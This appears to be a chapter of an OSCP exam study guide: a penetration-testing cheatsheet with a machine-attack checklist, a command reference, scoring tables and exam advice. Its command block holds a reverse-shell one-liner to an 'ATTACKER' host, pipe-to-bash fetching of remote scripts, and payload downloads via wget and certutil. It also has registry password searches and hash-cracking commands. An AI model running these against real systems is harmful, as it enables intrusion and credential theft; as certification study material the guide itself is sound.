# 20 — Master Cheatsheet — Complete OSCP Reference

[← Back to index](README.md)

## 20.1 Machine Attack Checklist

| Step | Action | Commands / Notes |
|------|--------|------------------|
| 1 | Scan all ports | Fast full-port then detailed: `nmap -p- --min-rate 5000` / `nmap -sV -sC -p PORTS` |
| 2 | Web enum | Directory fuzz + nikto + source review: `gobuster` + `ffuf` + `nikto -h` + `curl robots.txt` |
| 3 | SMB enum | Null session + shares + RID cycle: `enum4linux-ng` / `smbclient -L` / `crackmapexec` |
| 4 | Research vulns | searchsploit + Google each service version: `searchsploit SERVICE VERSION` |
| 5 | Exploit foothold | Modify and run exploit; catch reverse shell: `msfvenom` + netcat listener / custom exploit |
| 6 | Stabilise shell | Python PTY + stty raw: `python3 -c 'import pty; pty.spawn("/bin/bash")'` |
| 7 | LinPEAS/WinPEAS | Run automated privesc enum: `curl linpeas.sh \| bash` / `.\winPEASx64.exe` |
| 8 | Manual enum | `sudo -l`, SUID, cron, services, passwords — check GTFOBins for every finding |
| 9 | Escalate | Exploit privesc vector to root/SYSTEM: Potato / SUID / cron / service exploit |
| 10 | Capture flags | Screenshot with `whoami` + hostname + IP + flag |

## 20.2 Quick Command Reference

```bash
# ── SCANNING ──────────────────────────────────────────────
sudo nmap -p- --min-rate 5000 -T4 TARGET -oA nmap/allports
sudo nmap -sV -sC -p$PORTS TARGET -oA nmap/detailed
sudo nmap -sU --top-ports 20 TARGET

# ── WEB ───────────────────────────────────────────────────
gobuster dir -u http://TARGET -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,html,txt -t 50
nikto -h http://TARGET
whatweb -a 3 http://TARGET

# ── SMB ───────────────────────────────────────────────────
enum4linux-ng -A TARGET
crackmapexec smb TARGET --shares -u '' -p ''
smbclient -L //TARGET -N

# ── REVERSE SHELLS ────────────────────────────────────────
nc -lnvp 4444
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
python3 -c 'import pty; pty.spawn("/bin/bash")'
stty raw -echo; fg

# ── LINUX PRIVESC ─────────────────────────────────────────
sudo -l
find / -perm -u=s -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
/tmp/pspy64
curl -L linpeas.sh | bash

# ── WINDOWS PRIVESC ───────────────────────────────────────
whoami /priv
wmic service get name,pathname | findstr /iv auto | findstr /iv C:\Windows
reg query HKLM /f password /t REG_SZ /s
.\JuicyPotatoNG.exe -t * -p cmd.exe -a '/c whoami'

# ── FILE TRANSFERS ────────────────────────────────────────
python3 -m http.server 8000
wget http://ATTACKER:8000/file -O /tmp/file
# (New-Object Net.WebClient).DownloadFile('http://ATTACKER:8000/file.exe','C:\Temp\file.exe')
certutil -urlcache -split -f http://ATTACKER:8000/file.exe C:\Temp\file.exe

# ── CRACKING ──────────────────────────────────────────────
hashcat -m 0    hash.txt rockyou.txt   # MD5
hashcat -m 1000 hash.txt rockyou.txt   # NTLM
hashcat -m 1800 hash.txt rockyou.txt   # SHA-512crypt
john hash.txt --wordlist=rockyou.txt
```

## 20.3 OSCP Exam Scoring Quick Reference

| Machine Type | Points | Notes |
|--------------|--------|-------|
| Standalone (Easy) | 10 pts (5 user + 5 root) | Need BOTH flags for full points |
| Standalone (Medium) | 20 pts (10 user + 10 root) | Need BOTH flags for full points |
| Standalone (Hard) | 25 pts (OSCP classic) — check current format | Current format may differ |
| Active Directory Set | 40 pts total | ALL machines must be compromised — all or nothing |
| Bonus Points | Up to 10 pts | 30+ lab machines + all exercises submitted |
| Pass Threshold | 70 pts | Must also submit valid report within 24 hours |

## 20.4 Common Vulnerabilities by Service

| Service | Common CVEs / Techniques | Tools |
|---------|--------------------------|-------|
| SMB 445 | MS17-010 (EternalBlue), MS08-067, null sessions, relay attacks | Metasploit, impacket, crackmapexec |
| HTTP/HTTPS | SQLi, LFI/RFI, SSTI, XXE, file upload, command injection | Burp Suite, sqlmap, gobuster, nikto |
| FTP 21 | Anonymous login, FTP bounce, brute force | ftp, hydra, nmap scripts |
| SSH 22 | Weak passwords, key reuse, outdated version CVEs | ssh-audit, hydra, searchsploit |
| SMTP 25 | User enumeration, open relay | smtp-user-enum, telnet |
| RDP 3389 | BlueKeep (CVE-2019-0708), credential brute force | Metasploit, hydra, xfreerdp |
| MSSQL 1433 | SA login, xp_cmdshell, linked servers | impacket-mssqlclient, Metasploit |
| MySQL 3306 | Root with no password, UDF injection, INTO OUTFILE | mysql, Metasploit |
| WinRM 5985 | Valid credentials from other services | evil-winrm, crackmapexec |

---

## Final OSCP Advice — *Try Harder*

1. **Enumerate thoroughly before exploiting** — 80% of OSCP machines reward methodical enumeration.
2. **When stuck:** go back and scan ports you might have missed, check ALL web directories, read source code carefully.
3. **Screenshot everything as you go** — don't lose points because you forgot a proof screenshot.
4. **The AD set is worth 40 points** — treat it as its own mini exam within the exam.
5. **Take 30-minute breaks** when stuck for more than 2 hours — fresh eyes find things tired eyes miss.
6. **Read the exam report template before exam day** — know exactly what format and screenshots are required.
7. **Use Metasploit on only ONE machine** — save it for the machine you absolutely need it on.

---

[← Prev: 19 — Exam Strategy](19-exam-strategy.md) | [Back to index](README.md)
